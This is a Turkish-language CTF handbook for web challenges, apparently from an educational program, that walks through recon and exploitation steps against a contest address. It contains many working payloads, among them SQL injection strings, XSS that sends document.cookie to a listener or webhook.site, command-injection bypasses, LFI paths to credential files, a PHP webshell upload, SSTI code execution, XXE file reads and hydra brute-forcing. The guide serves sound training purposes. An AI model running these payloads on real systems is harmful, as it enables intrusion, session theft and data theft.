# Web — CTF El Rehberi

Sana bir web sitesi adresi verilir. Kolay soruların çoğu yalnızca tarayıcıyla çözülür. Sırayı bozma: önce bak, sonra dene, en son otomatik araç kullan.

> Bunları **yalnızca yarışmanın verdiği adreste** dene. Örnek adres: `http://challenge.site`

> **⚠️ Komutlarda `yarismaformati` yazan yere girdiğin yarışmanın flag formatını yaz.** Örneğin `stmctf{`, `bayraksende{`, `mebrobot{`.

## Sırayla yap

- [ ] [1. Tarayıcıyla bak](#1-tarayıcıyla-bak): kaynak kod, robots.txt, çerez
- [ ] [2. Siteyi kullan](#2-siteyi-kullan-ve-değerleri-değiştir): adresteki ve formdaki değerleri değiştir
- [ ] [3. Burp ile araya gir](#3-burp-suite)
- [ ] [4. Gördüğüne göre dene](#4-ne-görüyorsun-ne-deneyeceksin): **açığın adını bulduran tablo burada**
- [ ] [5. Gizli sayfaları tara](#5-dizin-ve-dosya-keşfi), yasak değilse

**Türünü zaten biliyorsan doğrudan git:**

| | | |
|---|---|---|
| [SQL Injection](#6-sql-injection) | [XSS](#7-xss) | [Command Injection](#8-command-injection) |
| [LFI, dosya okuma](#9-lfi-dosya-okuma) | [Dosya yükleme](#10-dosya-yükleme) | [SSTI](#11-ssti) |
| [SSRF](#12-ssrf) | [XXE](#13-xxe) | [IDOR ve yetki](#14-idor-ve-yetki) |
| [JWT ve çerez](#15-jwt-ve-çerezler) | [Giriş ekranı](#16-giriş-ekranı) | [Diğer tarzlar](#17-diğer-tarzlar) |

**Yarışmadan önce kur:**

```bash
sudo apt install burpsuite gobuster ffuf sqlmap hydra nikto wpscan webshells pipx
pipx install git-dumper
pipx install 'flask-unsign[wordlist]'
git clone https://github.com/swisskyrepo/PayloadsAllTheThings
```

Sonuncusu her açık türü için hazır örnekler içerir, internet kapalıyken çok işe yarar.

## 1. Tarayıcıyla bak

| Nereye? | Nasıl? | Ne arıyorsun? |
|---|---|---|
| Kaynak kod | `Ctrl+U`, sonra `Ctrl+F` | **Yarışmanın flag formatı** (`stmctf{` gibi), `flag`, `<!--`, `password`, `admin`, `hidden` |
| JavaScript dosyaları | Kaynak koddaki `.js` bağlantılarına tıkla | Parola, gizli adres, `if (...)` kontrolü |
| Gizli sayfalar | Adresin sonuna `/robots.txt` yaz | `Disallow` satırındaki sayfaları aç |
| Çerezler | `F12` → `Application` (Firefox'ta `Storage`) → `Cookies` | `admin=0`, `role=user`, Base64 metin |
| Gelen cevaplar | `F12` → `Network` → sayfayı yenile → ilk satır → `Headers` | `X-Flag` gibi garip başlıklar |
| Konsol | `F12` → `Console` | Yazılmış mesajlar |

**Şu adresleri de elle dene:**

```text
/robots.txt   /sitemap.xml   /admin   /login   /flag   /flag.txt
/backup   /backup.zip   /index.php.bak   /index.php~   /.git/HEAD   /.env
```

**Çerez değiştirme:** Çerezin değerine çift tıkla, `0` yerine `1`, `user` yerine `admin`, `false` yerine `true` yaz, sayfayı yenile. Değer Base64 ise önce CyberChef'te çöz, değiştir, `To Base64` ile geri çevir.

## 2. Siteyi kullan ve değerleri değiştir

- Adreste `?id=5` varsa `0`, `1`, `2`, `-1`, `9999` dene. Başkasının sayfası açılabilir.
- Adreste `/user/3` gibi bir sayı varsa aynısını yap.
- Fiyat, miktar gibi alanlara `-1` veya `0` yaz.
- Formdaki uzunluk sınırını kaldır: kutuya sağ tık → `İncele` → `maxlength` veya `disabled` yazısını sil.
- Giriş yaptıysan çıkış yapıp aynı adresi tekrar aç. Açılıyorsa yetki kontrolü yoktur.
- Gizli alanlara bak: `<input type="hidden" name="admin" value="0">` → `1` yap, formu gönder.
- Basit parolaları dene: `admin:admin`, `admin:password`, `admin:123456`, `test:test`

[Wappalyzer](https://www.wappalyzer.com/) eklentisi sitenin hangi yazılımı ve sürümü kullandığını gösterir. Sürümü Google'da `vulnerability` kelimesiyle arat.

## 3. Burp Suite

Tarayıcıda göremediğin ve değiştiremediğin istekler için. Kali'de hazır gelir.

1. `burpsuite` aç → `Proxy` → `Open browser`. Açılan tarayıcıda siteye gir.
2. `Proxy > HTTP history` listesinde isteklere bak.
3. İlginç isteğe sağ tıkla → `Send to Repeater`.
4. `Repeater` sekmesinde değeri değiştir, `Send` bas, cevabı oku.

**Repeater'da neyi değiştireyim?**

| Soru bunu diyorsa | Değiştir veya ekle |
|---|---|
| "Yalnızca telefondan girilir", "yalnızca X tarayıcısı" | `User-Agent:` satırı |
| "Yalnızca bizim siteden gelenler" | `Referer: http://challenge.site` |
| "Yalnızca sunucunun kendisi", "localhost" | `X-Forwarded-For: 127.0.0.1` |
| "Yönetici değilsin" | `Cookie:` satırı |
| "Bu yöntem kabul edilmiyor" | Baştaki `GET` yerine `POST` veya `PUT` |

Terminalden de yapılır:

```bash
curl -i http://challenge.site/
curl -A 'iPhone' -H 'X-Forwarded-For: 127.0.0.1' -b 'admin=1' http://challenge.site/
```

## 4. Ne görüyorsun, ne deneyeceksin?

Tek tek dene, cevaptaki **değişikliğe** bak. Bir şey değiştiyse doğru yoldasın.

| Gördüğün | Dene | Böyle olursa | Git |
|---|---|---|---|
| Giriş formu, arama kutusu, `?id=1` | `'` | Hata verirse veya sayfa bozulursa | [SQL Injection](#6-sql-injection) |
| Yazdığın şey ekranda aynen çıkıyor | `{{7*7}}` | `49` yazarsa | [SSTI](#11-ssti) |
| Yazdığın şey ekranda aynen çıkıyor | `<b>test</b>` | Kalın yazarsa | [XSS](#7-xss) |
| "Yöneticiye mesaj gönder", "linki bildir" | `<b>test</b>` | Mesajı bir bot okuyorsa | [XSS](#7-xss) |
| "IP yaz, ping atalım" | `127.0.0.1; ls` | Dosya listesi gelirse | [Command Injection](#8-command-injection) |
| `?page=about.php`, `?file=`, `?lang=tr` | `../../../../etc/passwd` | `root:x:0:0` görünürse | [LFI](#9-lfi-dosya-okuma) |
| Dosya veya resim yükleme | Küçük bir `.php` yükle | Yüklenen dosya açılıyorsa | [Dosya yükleme](#10-dosya-yükleme) |
| "Adres ver, sayfayı getirelim", `?url=` | `http://127.0.0.1/` | İç sayfa gelirse | [SSRF](#12-ssrf) |
| XML gönderiliyor, SVG veya DOCX yükleniyor | [13](#13-xxe) örneği | Dosya içeriği gelirse | [XXE](#13-xxe) |
| `?id=5`, `/user/5`, `/fatura/12` | Sayıyı değiştir | Başkasının sayfası açılırsa | [IDOR](#14-idor-ve-yetki) |
| Çerez `eyJ` ile başlıyor | Çöz ve değiştir | İçinde `user`, `admin` varsa | [JWT ve çerez](#15-jwt-ve-çerezler) |
| Yalnızca giriş ekranı var | `admin:admin` | | [Giriş ekranı](#16-giriş-ekranı) |
| Hiçbiri | | | [Dizin keşfi](#5-dizin-ve-dosya-keşfi), [Diğer tarzlar](#17-diğer-tarzlar) |

**Yazdığın satır çalışmıyorsa:** Adres çubuğunda `&`, `#`, `+` ve boşluk bozulur. `#` yerine `%23`, `&` yerine `%26`, boşluk yerine `%20` yaz veya CyberChef `URL Encode` kullan.

**Elindeki örnekler yetmediyse:** Uzun listeler ve hepsini otomatik deneyen komutlar → [Wordlistler](Wordlistler/README.md#web-payload-listeleri). Türün adını [PortSwigger Academy](https://portswigger.net/web-security/all-topics) sayfasında aç.

## 5. Dizin ve dosya keşfi

Linki olmayan gizli sayfaları bulur. **Kurallarda yasaksa kullanma**, siteye çok istek gönderir.

```bash
# Önce bu
gobuster dir -u http://challenge.site -w /usr/share/wordlists/dirb/common.txt

# Uzantılarla
gobuster dir -u http://challenge.site -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak,zip,html

# Bulduğun klasörün içini de tara
gobuster dir -u http://challenge.site/admin -w /usr/share/wordlists/dirb/common.txt -x php,txt
```

| Çıktı | Yap |
|---|---|
| `200` | Tarayıcıda aç |
| `301`, `302` | Klasör veya yönlendirme. Aç, içini de tara |
| `401`, `403` | Yasak ama **var**. Altını tara, [14](#14-idor-ve-yetki)'teki yolları dene |
| `500` | Sayfa çöktü. Eksik parametre istiyor olabilir |
| Her adrese `200` | Çıkan sayfanın boyutunu ekle: `--exclude-length 1234` |

**Çıkmadıysa:** Türkçe sayfa adları, yedek dosyalar ve gizli parametreler → [Wordlistler](Wordlistler/README.md#web-gizli-sayfa-bulma)

**Alt alan adı** (soru `admin.challenge.site` gibi bir şey ima ediyorsa):

```bash
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://challenge.site -H 'Host: FUZZ.challenge.site' -ac
```

Bulduğunu `/etc/hosts` dosyasına ekle: `echo '10.0.2.5 admin.challenge.site' | sudo tee -a /etc/hosts`

**Bilinen eksikleri tara:** `nikto -h http://challenge.site`

### `.git` klasörü açıksa

`/.git/HEAD` adresi `ref:` ile başlayan bir yazı gösteriyorsa sitenin kodunu indir:

```bash
git-dumper http://challenge.site/.git/ kod
cd kod
git log -p | grep -iE 'yarismaformati{|flag{|password|secret'
```

Devamı: [Misc rehberi, Git deposu](Misc.md#6-git-deposu)

## 6. SQL Injection

Site, yazdığını veritabanı sorgusuna katıyor. `'` yazınca hata çıkması en belirgin işarettir.

### Giriş formunu atlatma

Kullanıcı adına sırayla yaz, parolaya rastgele bir şey yaz:

```text
admin'-- -
admin'#
' OR 1=1-- -
admin' or '1'='1'-- -
" OR 1=1-- -
```

Olmadıysa kullanıcı adına `admin`, **parolaya** `' OR '1'='1` yaz.

### Otomatik: sqlmap (yasak değilse)

```bash
# Adreste ?id=1 gibi bir şey varsa
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch --dbs
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch -D VERITABANI --tables
sqlmap -u 'http://challenge.site/urun.php?id=1' --batch -D VERITABANI -T TABLO --dump

# Form varsa
sqlmap -u 'http://challenge.site/login.php' --data 'username=a&password=b' --batch --dbs

# Giriş yaptıktan sonraki bir sayfaysa çerezini de ver
sqlmap -u 'http://challenge.site/urun.php?id=1' --cookie 'PHPSESSID=abc123' --batch --dbs
```

- `information_schema`, `mysql`, `test` dışındaki veritabanına bak.
- Bir şey bulamazsa sonuna `--level 3 --risk 2` ekle. Yazdığın engelleniyorsa `--tamper=space2comment` ekle.

### Elle: UNION

**1. Kaç sütun var?** Hata verene kadar artır. `4` hata verdiyse 3 sütun vardır.

```text
?id=1 order by 3
?id=1 order by 4
```

**2. Hangi sütun ekranda görünüyor?** Sayfada `2` veya `3` yazısını ara.

```text
?id=-1 union select 1,2,3
```

**3. Görünen sayının yerine istediğini yaz.** (Örnekte `2`)

```text
?id=-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()
?id=-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='kullanicilar'
?id=-1 union select 1,group_concat(kadi,':',parola),3 from kullanicilar
```

| Durum | Değişiklik |
|---|---|
| Kutuya yazı giriliyor (arama gibi) | Başına `'`, sonuna `-- -` koy: `' union select 1,2-- -` |
| `information_schema` hata veriyor (SQLite) | `' union select group_concat(sql),2 from sqlite_master-- -` |
| Boşluk engelli | Boşluk yerine `/**/` |
| `union`, `select` engelli | `UnIoN SeLeCt` |
| Hata da sonuç da görünmüyor | `1 and 1=1` ile `1 and 1=2` farklı sayfa veriyorsa açık vardır, sqlmap kullan |

Çıkan parola uzun ve anlamsızsa hash'tir: [CrackStation](https://crackstation.net/) sayfasına yapıştır.

**Site MongoDB kullanıyorsa** (NoSQL): Burp'te `username=admin&password[$ne]=x` gönder. İstek JSON ise: `{"username":"admin","password":{"$ne":null}}`

## 7. XSS

Yazdığın kod sayfayı açan kişinin tarayıcısında çalışır. Sırayla dene, ekranda uyarı kutusu çıkarsa oldu:

```text
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><img src=x onerror=alert(1)>
" autofocus onfocus=alert(1) x="
```

Kaynağa bak (`Ctrl+U`), yazdığın nereye düşmüş?

| Yazdığın burada | Kullan |
|---|---|
| Düz metin içinde | İlk üç satır |
| `value="..."` içinde | `">` ile başlayan satır, olmazsa son satır |
| `<script>` içinde, tırnak arasında | `';alert(1);//` |
| `script` kelimesi siliniyor | `<img ...>` veya `<ScRiPt>` |

**Flag nerede?**

- Uyarı kutusu çıkınca flag kendiliğinden gösterilebilir.
- Soru "yönetici mesajını okuyacak" diyorsa flag **yöneticinin çerezindedir**. Çerezi kendine gönderttir:

1. Kendi bilgisayarında dinle: `python3 -m http.server 8000`
2. IP adresini öğren: `ip a` (örnekte `10.0.2.4`)
3. Mesaj olarak gönder:

```text
<script>fetch('http://10.0.2.4:8000/?c='+document.cookie)</script>
<img src=x onerror="fetch('http://10.0.2.4:8000/?c='+document.cookie)">
```

4. Terminalde `GET /?c=flag=...` satırını bekle. Gelen değeri kendi çerezine yazman gerekebilir.

Site internetteyse sana ulaşamaz; IP yerine [webhook.site](https://webhook.site/) sayfasının verdiği adresi yaz.

## 8. Command Injection

Site yazdığını terminal komutuna katıyor. Sırayla dene:

```text
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 && id
127.0.0.1 || id
$(id)
"; id; "
```

`uid=33(www-data)` gibi bir yazı gelirse oldu. `id` yerine sırayla:

```text
ls -la
ls -la /
cat flag.txt
find / -name '*flag*' 2>/dev/null
```

| Durum | Yap |
|---|---|
| Boşluk engelli | `cat${IFS}flag.txt` veya `cat<flag.txt` |
| `cat` engelli | `tac flag.txt`, `head flag.txt`, `c'a't flag.txt` |
| `flag` engelli | `cat fl*`, `cat f?ag.txt` |
| `;` engelli | `\|`, `&&`, `%0a` (Burp'te) |
| Çıktı görünmüyor | `; sleep 5` yaz. Sayfa 5 saniye geç açılıyorsa çalışıyor demektir. Sonra `; ls > cikti.txt` yaz, tarayıcıda `/cikti.txt` aç |
| Makineyi ele geçirmen gerekiyor | [Reverse shell](ReverseShell.md) |

## 9. LFI (dosya okuma)

```text
?page=../../../../etc/passwd
?page=../../../../flag.txt
?page=/etc/passwd
?page=....//....//....//....//etc/passwd
?page=..%252f..%252f..%252f..%252fetc/passwd
```

**Sayfanın kaynak kodunu oku** (PHP). Base64 gelir, CyberChef'te çöz, içinde parola veya flag ara:

```text
?page=php://filter/convert.base64-encode/resource=index.php
?page=php://filter/convert.base64-encode/resource=config.php
```

Sonuna kendisi `.php` ekliyorsa `resource=config` yaz.

**Hangi dosyaya bakayım?**

| Dosya | Neden? |
|---|---|
| `/flag`, `/flag.txt`, `/var/www/html/flag.txt`, `/home/KULLANICI/flag.txt` | Flag |
| `/etc/passwd` | Kullanıcı adları |
| `/proc/self/environ`, `/proc/self/cmdline` | Ortam değişkenlerinde flag, çalışan programın adı |
| `config.php`, `.env`, `app.py`, `../app.py` | Parola ve gizli anahtar |
| `/home/KULLANICI/.ssh/id_rsa` | SSH ile giriş |

Hepsini otomatik dene: [Wordlistler](Wordlistler/README.md#web-payload-listeleri) içindeki `lfi.txt` ve `linux_dosyalari.txt`

## 10. Dosya yükleme

**1. Zararsız bir dosyayla dene.** Yükledikten sonra tarayıcıda aç, `49` yazıyorsa PHP çalışıyordur:

```bash
echo '<?php echo 7*7; ?>' > deneme.php
```

**Dosyam nereye gitti?** Yükleme mesajını oku, resme sağ tık → yeni sekmede aç. Yoksa `/uploads/`, `/upload/`, `/files/`, `/images/`, `/yuklemeler/` dene.

**2. Kabul etmiyorsa sırayla:**

| Engel | Aşma |
|---|---|
| `.php` yasak | `.phtml`, `.php5`, `.phar`, `.pHp` uzantısını dene |
| Yalnızca `.jpg`, `.png` | `deneme.php.jpg`, `deneme.jpg.php` |
| "Yalnızca resim" (tür kontrolü) | Burp'te `Content-Type: application/x-php` satırını `image/png` yap |
| "Bu gerçek bir resim değil" | Dosyanın en başına `GIF89a` yaz: `(echo GIF89a; cat deneme.php) > deneme2.php` |
| Tarayıcı izin vermiyor | Dosyayı `deneme.jpg` yap, yüklerken Burp'te adını `deneme.php` olarak değiştir |

**3. Çalışınca flag'i oku:**

```bash
echo '<?php echo file_get_contents("/flag.txt"); ?>' > oku.php
```

**Komut çalıştırmak için** Kali'de hazır dosya vardır. Yükle, adresin sonuna komutu yaz:

```bash
cp /usr/share/webshells/php/simple-backdoor.php .
```

```text
/uploads/simple-backdoor.php?cmd=ls /
/uploads/simple-backdoor.php?cmd=cat /flag.txt
```

**4. Makineyi ele geçirmen gerekiyorsa** (VM soruları) → [Reverse shell](ReverseShell.md)

Yalnızca SVG yüklenebiliyorsa [XXE](#13-xxe) ve [XSS](#7-xss) dene. ZIP yüklenip açılıyorsa Google'da `zip slip ctf` arat.

## 11. SSTI

Yazdığın `{{7*7}}` ekranda `49` olduysa. Olmadıysa `${7*7}`, `<%= 7*7 %>`, `#{7*7}` dene.

**`{{7*'7'}}` yaz:** `7777777` çıkarsa Python'dır (Jinja2), en sık çıkan budur. Sırayla:

```text
{{config}}
{{ cycler.__init__.__globals__.os.popen('ls').read() }}
{{ cycler.__init__.__globals__.os.popen('cat flag.txt').read() }}
```

İlkinde `SECRET_KEY` veya flag ara. Çalışmazsa `cycler.__init__` yerine `lipsum` yaz.

`49` çıkarsa PHP'dir (Twig). Başka bir dildeyse: indirdiğin `PayloadsAllTheThings` klasöründe `Server Side Template Injection` bölümünü aç.

**Otomatik** (yasak değilse): `sudo apt install sstimap`, sonra `sstimap -u 'http://challenge.site/?ad=test'`. Olmazsa [Wordlistler](Wordlistler/README.md#web-payload-listeleri) içindeki `ssti.txt`

## 12. SSRF

Verdiğin adrese **sunucunun kendisi** gidiyor. Dışarıdan açılmayan sayfaları ona açtır:

```text
http://127.0.0.1/
http://127.0.0.1/admin
http://127.0.0.1/flag
http://localhost:8080/
file:///etc/passwd
file:///flag.txt
```

**`127.0.0.1` yasaksa** aynı yere giden başka yazılışlar:

```text
http://127.1/
http://0.0.0.0/
http://2130706433/
http://0x7f000001/
http://LOCALHOST/
```

**İçeride hangi kapı açık?** Boş cevapların boyutunu `-fs` ile gizle:

```bash
seq 1 10000 > kapilar.txt
ffuf -w kapilar.txt -u 'http://challenge.site/getir?url=http://127.0.0.1:FUZZ/' -fs 0
```

Önce elle bak: `80`, `3000`, `5000`, `8000`, `8080`, `8888`

## 13. XXE

Site XML kabul ediyorsa. Burp'te isteğin gövdesini bununla değiştir:

```xml
<?xml version="1.0"?>
<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<a>&x;</a>
```

- Sitenin kendi XML'i varsa **onu bozma**: yalnızca `<!DOCTYPE ...>` satırını ekle, ekranda görünen alanın içine `&x;` yaz.
- `file:///etc/passwd` çalıştıysa `file:///flag.txt` yaz.
- PHP dosyası okumak için: `php://filter/convert.base64-encode/resource=index.php`, çıkanı Base64'ten çöz.
- İstek JSON ise `Content-Type` satırını `application/xml` yapıp XML göndermeyi dene.
- **SVG yükleniyorsa** şu dosyayı yükle, sonra resmi aç:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///flag.txt">]>
<svg xmlns="http://www.w3.org/2000/svg" width="900" height="100"><text x="10" y="50">&x;</text></svg>
```

## 14. IDOR ve yetki

Site "bu senin mi?" diye sormuyor. Araç gerekmez, değer değiştirmek yeter.

| Gördüğün | Dene |
|---|---|
| `?id=5`, `/user/5` | `0`, `1`, `2`, `4`, `6`, `100`, `1337` |
| `?user=ali` | `admin`, `root`, `administrator` |
| `?id=MTI=` | Base64'tür. Çöz, değiştir, geri çevir |
| 32 karakterlik garip değer | MD5 olabilir, [CrackStation](https://crackstation.net/). `1` sayısının MD5'ini yazıp dene |
| `role=user`, `isAdmin=false` | `admin`, `true` |
| Kayıt veya profil formu | Burp'te sonuna `&role=admin`, `&admin=1` ekle. JSON ise `"isAdmin":true` ekle |

**Bütün sayıları otomatik dene:**

```bash
seq 0 500 > sayilar.txt
ffuf -w sayilar.txt -u 'http://challenge.site/profil?id=FUZZ' -b 'session=CEREZIN' -mr 'yarismaformati{'
```

`-mr ...` yerine `-ac` yazarsan farklı cevap veren sayfaları gösterir.

**`/admin` sayfası `403` veriyorsa:** `/admin/`, `/ADMIN`, `/admin/.`, `//admin//`, `/admin..;/` dene. Burp'te `X-Forwarded-For: 127.0.0.1` satırını ekle, `GET` yerine `POST` dene.

## 15. JWT ve çerezler

### `eyJ` ile başlıyor, iki nokta var: JWT

1. CyberChef `JWT Decode` ile oku. Flag doğrudan içinde olabilir.
2. `"admin": false`, `"user": "ali"` gibi bir alan varsa değiştir. Önce **imzasız** dene: CyberChef `JWT Sign` → algoritma `None` → çıkanı çereze yapıştır. Sonunda nokta kaldığından emin ol.
3. Olmadıysa gizli anahtarı kır:

```bash
echo 'BURAYA_TOKEN' > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt
```

4. Anahtarı CyberChef `JWT Sign` içine yaz, algoritma `HS256`, alanı değiştir, yeni değeri çereze koy.

Kısa anahtar listesi de var: [Wordlistler](Wordlistler/README.md#parola-listeleri) içindeki `jwt_anahtarlari.txt`

### Flask çerezi

Site Python ise ve çerezin adı `session` ise:

```bash
flask-unsign --decode --cookie 'CEREZ'
flask-unsign --unsign --cookie 'CEREZ'
flask-unsign --sign --cookie "{'admin': True}" --secret 'BULUNAN_ANAHTAR'
```

Sırayla: içini okur, anahtarı bulur, yeni çerez üretir. Anahtar [SSTI](#11-ssti) ile `{{config}}` çıktısından veya [LFI](#9-lfi-dosya-okuma) ile `app.py` dosyasından da çıkabilir.

### Diğer çerezler

| Çözülmüş hali | Yap |
|---|---|
| `admin=0`, `user` | Değiştir, geri kodla |
| `O:4:"User":...{...b:0;}` | PHP nesnesi. `b:0` yerine `b:1` yap, Base64'e geri çevir. Yazı uzunluğu değişirse `s:4:` içindeki sayıyı da düzelt |
| 32 veya 64 karakter hex | Hash olabilir. `admin` kelimesinin MD5 veya SHA256 halini dene |
| `gASV` ile başlıyor | Python pickle. Google'da `pickle deserialization ctf` |
| `rO0` ile başlıyor | Java nesnesi. Google'da `ysoserial ctf` |

## 16. Giriş ekranı

Sırayla:

1. Kaynak kod (`Ctrl+U`) ve `.js` dosyaları: parola orada olabilir.
2. Hazır parolalar: `admin:admin`, `admin:password`, `admin:123456`, `test:test`, `guest:guest`. Program adı yazıyorsa Google'da `PROGRAM default password`.
3. [SQL Injection](#6-sql-injection) satırları.
4. Kayıt ol, normal kullanıcıyla gir, [IDOR](#14-idor-ve-yetki) ve [çerez](#15-jwt-ve-çerezler) dene.
5. `admin` yerine `admin ` (sonunda boşluk) veya `Admin` adıyla kayıt ol.
6. "Şifremi unuttum" sayfası: gelen linkte `?user=` veya basit bir sayı var mı?
7. Mesajlara bak: "böyle bir kullanıcı yok" ile "parola yanlış" farklıysa doğru kullanıcı adını bulmuşsundur.

**Parola denetme** (yasak değilse). `Hatali` yerine yanlış girişte sayfada çıkan kelimeyi yaz:

```bash
hydra -l admin -P Wordlistler/parola/rockyou_ilk_1000.txt challenge.site http-post-form '/login.php:username=^USER^&password=^PASS^:Hatali'
```

Kapı 80 değilse `challenge.site -s 8080` yaz. Parola sitedeki bir kelimeyse: [özel liste üret](Wordlistler/OzelListe.md)

## 17. Diğer tarzlar

| Gördüğün | Dene |
|---|---|
| Kodda `==` veya `strcmp` var (PHP) | Parola yerine dizi gönder: `?pass[]=1` (eski PHP). MD5 `0e` ile başlıyorsa `240610708` veya `QNKCDZO` yaz |
| Kod gösteriliyor, `?source` linki var | Kodu oku. Anlamadığın fonksiyonu Google'da `php ADI ctf` ile arat |
| `/graphql` | `{__schema{types{name fields{name}}}}` gönder, ilginç alanı iste: `{flag}` |
| `/api/...` | `/api`, `/api/docs`, `/swagger`, `/openapi.json`, `/api/v1/users` aç. `v2` yerine `v1` yaz |
| WordPress | `wpscan --url http://challenge.site -e u,vp`, `/wp-json/wp/v2/users` |
| Kupon, para, oy sorusu | Aynı isteği aynı anda çok kez gönder (aşağıda) |
| Eksi miktar, `0` fiyat | Burp'te değeri `-1`, `0`, `0.01`, `99999999` yap |
| Kod kontrolü JavaScript'te | `F12` → `Console`. Fonksiyonu kendin çağır veya sonucu değiştir |
| JavaScript okunmuyor, karışık | `F12` → `Sources` → `{}` düğmesi. `.js.map` dosyası var mı? |
| JSON alan Node.js sitesi | `{"__proto__":{"isAdmin":true}}` |
| `?next=`, `?redirect=` | `https://example.com` yaz. Yönlendiriyorsa yönetici botuna link gönderme sorusunda kullanılır |
| Sayaç, CAPTCHA, "1 saniyede çöz" | Python ile `requests` kullan, Google'da `ctf python requests session` |
| Sitede yazılım adı ve sürüm | `searchsploit AD SURUM`, Google'da `AD SURUM exploit` ([örnek](VM_Linux.md#52-searchsploit-ile)) |

**Aynı anda çok istek** (kupon sorusu):

```bash
seq 30 | xargs -P 30 -I{} curl -s -b 'session=CEREZIN' -d 'kupon=INDIRIM10' http://challenge.site/kupon
```

## Takıldım

- [ ] Kaynak kodu ve **bütün** `.js` dosyalarını okudum.
- [ ] Çerezleri çözüp değiştirdim.
- [ ] `robots.txt`, `.git`, `.env`, `backup.zip` denedim.
- [ ] Her kutuya `'`, `{{7*7}}` ve `<b>test</b>` yazdım.
- [ ] Adresteki her sayıyı ve kelimeyi değiştirdim.
- [ ] Burp'te isteklerde sayfada görünmeyen bir parametre var mı diye baktım.
- [ ] Soru başlığı bir açığın veya aracın adını çağrıştırıyor mu?
- [ ] Sitede yazan yazılım adını ve sürümünü Google'da `ctf writeup` ile arattım.
- [ ] Sayfadaki garip metinleri [Crypto rehberi](Crypto.md) ile çözdüm.

> PİTO EduBounty — CTF El Rehberi. Terminal komutları Kali Linux için hazırlanmıştır.
